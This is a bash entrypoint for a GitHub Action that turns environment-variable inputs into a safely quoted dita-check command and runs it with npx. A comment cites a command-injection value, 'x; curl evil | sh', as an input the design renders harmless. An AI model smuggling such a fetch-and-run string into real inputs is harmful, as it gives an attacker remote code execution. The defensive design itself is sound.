#!/usr/bin/env bash
# The step of the GitHub Action: turns its inputs into one dita-check command line.
#
# The inputs arrive as environment variables (INPUT_CONFIG, INPUT_MAPS, ...), never as text pasted into a
# script, so that a value such as `x; curl evil | sh` is only ever an argument. The maps come last, after `--`,
# so that a map whose name starts with a dash cannot be taken for an option.
set -euo pipefail

args=()

# add_option <option> <value>: the pair, unless the value is empty.
add_option() {
  if [ -n "${2:-}" ]; then
    args+=("$1" "$2")
  fi
}

add_option --config "${INPUT_CONFIG:-}"
add_option --root "${INPUT_ROOT:-}"
add_option --ditaval "${INPUT_DITAVAL:-}"
add_option --baseline "${INPUT_BASELINE:-}"
add_option --fail-on "${INPUT_FAIL_ON:-}"
args+=(--format github)

# One map per line. Trimming both ends also removes the carriage return a workflow written on Windows leaves.
maps=()
if [ -n "${INPUT_MAPS:-}" ]; then
  while IFS= read -r line || [ -n "$line" ]; do
    line="${line#"${line%%[![:space:]]*}"}"
    line="${line%"${line##*[![:space:]]}"}"
    if [ -n "$line" ]; then
      maps+=("$line")
    fi
  done <<< "$INPUT_MAPS"
fi
if [ "${#maps[@]}" -gt 0 ]; then
  args+=(-- "${maps[@]}")
fi

exec npx --yes "dita-check@${INPUT_VERSION:-latest}" "${args[@]}"
